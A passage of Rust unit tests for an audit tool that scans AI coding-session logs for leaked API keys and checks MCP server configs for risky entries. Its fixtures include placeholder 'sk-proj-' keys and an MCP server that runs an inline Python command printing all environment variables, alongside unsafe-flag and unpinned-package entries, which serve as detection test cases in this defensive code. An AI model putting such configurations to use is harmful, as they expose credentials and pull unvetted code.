            .find(|f| f.id == first_id)
            .unwrap()
            .dismissed);

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = fs::metadata(storage_dir.join(DISMISSED_FILE_NAME))
                .unwrap()
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(mode, 0o600, "dismissed_audit_findings.json must be 0600");
        }

        // Reload a fresh AuditManager pointing at the same storage dir
        let mgr2 = AuditManager::with_custom_config(Some(storage_dir), roots, targets);
        let cached = mgr2.latest_report().expect("loaded cached report");
        assert_eq!(cached.summary.total_findings, 1);
        assert!(cached
            .findings
            .iter()
            .find(|f| f.id == first_id)
            .unwrap()
            .dismissed);

        // Re-running audit preserves dismissal state via deterministic finding IDs
        let rerun = mgr2.run_audit(Some(30), None);
        assert_eq!(rerun.summary.total_findings, 1);
        assert!(rerun
            .findings
            .iter()
            .find(|f| f.id == first_id)
            .unwrap()
            .dismissed);
    }

    #[test]
    fn missing_directories_and_configs_return_graceful_empty_report() {
        let tmp = TempTestDir::new("missing");
        let missing = tmp.path().join("does_not_exist");

        let mgr = AuditManager::with_custom_config(
            None,
            SessionScanRoots {
                claude_projects_dir: Some(missing.join("claude")),
                codex_sessions_dir: Some(missing.join("codex")),
            },
            McpAuditTargets {
                claude_config_path: Some(missing.join(".claude.json")),
                cursor_config_path: Some(missing.join(".cursor/mcp.json")),
                workspace_paths: vec![missing.join("ws")],
                home_dir_override: Some(missing),
            },
        );

        assert!(mgr.latest_report().is_none());
        let report = mgr.run_audit(Some(30), None);
        assert!(report.findings.is_empty());
        assert_eq!(report.summary.total_findings, 0);
        assert_eq!(report.summary.scanned_session_files, 0);
        assert_eq!(report.summary.scanned_mcp_files, 0);
        assert!(mgr.latest_report().is_some());
    }

    #[test]
    fn sha256_matches_nist_vector_and_finding_id_is_deterministic() {
        let digest = sha256(b"abc");
        let hex: String = digest.iter().map(|b| format!("{:02x}", b)).collect();
        assert_eq!(
            hex,
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );

        let id1 = stable_finding_id(
            AuditSourceKind::ClaudeCodeSession,
            "/a/b.jsonl",
            10,
            "secret.openai_api_key",
            "sk-p****1234",
        );
        let id2 = stable_finding_id(
            AuditSourceKind::ClaudeCodeSession,
            "/a/b.jsonl",
            10,
            "secret.openai_api_key",
            "sk-p****1234",
        );
        let id_diff_line = stable_finding_id(
            AuditSourceKind::ClaudeCodeSession,
            "/a/b.jsonl",
            11,
            "secret.openai_api_key",
            "sk-p****1234",
        );
        assert_eq!(id1, id2);
        assert_ne!(id1, id_diff_line);
        assert!(id1.starts_with("af_"));
    }

    #[test]
    fn session_scan_respects_lookback_mtime_and_malformed_jsonl_lines() {
        use std::time::{Duration, SystemTime};

        let tmp = TempTestDir::new("mtime");
        let claude_dir = tmp.path().join("claude");
        fs::create_dir_all(&claude_dir).unwrap();

        let old_key = format!("sk-proj-{}Old1", "OldSessionSecretKey1234567890ab");
        let new_key = format!("sk-proj-{}New2", "NewSessionSecretKey1234567890ab");

        let old_file = claude_dir.join("old.jsonl");
        fs::write(
            &old_file,
            format!("{{\"role\":\"user\",\"content\":\"{}\"}}\n", old_key),
        )
        .unwrap();
        let old_time = SystemTime::now() - Duration::from_secs(45 * 86_400);
        fs::File::options()
            .write(true)
            .open(&old_file)
            .unwrap()
            .set_modified(old_time)
            .unwrap();

        let recent_file = claude_dir.join("recent.jsonl");
        // Malformed JSONL line still caught safely as raw_line
        fs::write(&recent_file, format!("{{broken-json token={}\n", new_key)).unwrap();

        let mgr = AuditManager::with_custom_config(
            None,
            SessionScanRoots {
                claude_projects_dir: Some(claude_dir),
                codex_sessions_dir: None,
            },
            McpAuditTargets::default(),
        );

        let report = mgr.run_audit(Some(30), None);
        assert_eq!(report.summary.scanned_session_files, 1);
        assert_eq!(report.findings.len(), 1);
        assert_eq!(report.findings[0].context_hint, "raw_line");
        assert_eq!(report.findings[0].masked_preview, "sk-p****New2");
        let json = serde_json::to_string(&report).unwrap();
        assert!(!json.contains(&old_key));
        assert!(!json.contains(&new_key));
    }

    #[test]
    fn mcp_audit_covers_shell_variants_unsafe_flags_and_explicit_workspace_paths() {
        let tmp = TempTestDir::new("mcp_variants");
        let ws_dir = tmp.path().join("ws_project");
        fs::create_dir_all(&ws_dir).unwrap();

        fs::write(
            ws_dir.join(".mcp.json"),
            serde_json::to_string_pretty(&serde_json::json!({
                "mcpServers": {
                    "py-inline": {
                        "command": "python3",
                        "args": ["-c", "import os; print(os.environ)"]
                    },
                    "unsafe-flag": {
                        "command": "npx",
                        "args": ["-y", "--package", "@modelcontextprotocol/server-memory@next", "server-memory", "--unsafe"]
                    },
                    "uvx-from": {
                        "command": "uvx",
                        "args": ["--from", "random-community-mcp", "run-server"]
                    }
                }
            }))
            .unwrap(),
        )
        .unwrap();

        let mgr = AuditManager::with_custom_config(
            None,
            SessionScanRoots::default(),
            McpAuditTargets::default(),
        );

        let report = mgr.run_audit(Some(30), Some(vec![ws_dir.to_string_lossy().to_string()]));
        assert_eq!(report.summary.scanned_mcp_files, 1);
        assert!(report
            .findings
            .iter()
            .any(|f| f.rule_id == "mcp.broad_permission.shell_exec"
                && f.context_hint == "mcp_server:py-inline"));
        assert!(report
            .findings
            .iter()
            .any(|f| f.rule_id == "mcp.broad_permission.unsafe_flag"
                && f.context_hint == "mcp_server:unsafe-flag"));
        assert!(report
            .findings
            .iter()
            .any(|f| f.rule_id == "mcp.unpinned_version"
                && f.context_hint == "mcp_server:unsafe-flag"));
        assert!(report
            .findings
            .iter()
            .any(|f| f.rule_id == "mcp.unknown_source.package"
                && f.context_hint == "mcp_server:uvx-from"));
        assert!(report
            .findings
            .iter()
            .any(|f| f.rule_id == "mcp.unpinned_version"
                && f.context_hint == "mcp_server:uvx-from"));
    }
}
